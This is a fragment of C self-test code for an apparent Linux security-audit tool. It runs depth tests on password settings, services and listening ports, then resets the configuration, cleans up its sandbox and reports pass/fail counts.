    g_devnull = fopen("/dev/null", "w");
    if (!g_devnull) g_devnull = fopen("/dev/null", "w");

    setup_vroot();

    test_depth_login_defs_deception();
    test_depth_nullok_exact_strip();
    test_depth_auto_upgrades_exact();
    test_depth_q21_backdoor_flow();
    test_depth_answer_files_blocking();
    test_depth_services_strict();
    test_depth_listening_ports();
    test_depth_scenario_baseline();
    test_depth_profile_expected_value();

    /* 清理：恢复中性配置，释放 fake root，避免污染后续自测组 */
    set_cfg("[core]\ndestructive = false\nquarantine_enabled = true\nservice_allowlist_mode = false\n"
            "[linux.accounts]\nknown_passwords =\n"
            "[linux.password]\ndefault_new_password =\nweak_password_mode =\n"
            "[linux.services]\ndeny_services =\n"
            "[linux.network]\nexpected_listen_ports =\n"
            "[linux.files]\nmedia_scan_dirs =\nforensics_evidence_saved =\n"
            "[scenario]\nrequired_services =\n");
    unsetenv("CCS_AUDIT_ROOT");
    unsetenv("CCS_TEST_LISTENING_PORTS_FIXTURE");
    /* P2-35：组沙箱必须清理（旧 runner 成功跑完也泄漏 /tmp 残留）。 */
    if (rm_rf(g_sandbox) != 0)
        fprintf(stderr, "selftest: 清理沙箱失败：%s\n", g_sandbox);
    printf("selftest_m2_depth: PASS %d / FAIL %d\n", g_pass, g_fail);
    if (g_devnull) fclose(g_devnull);
}

int m2_depth_selftest_failures(void)
{
    return g_fail;
}
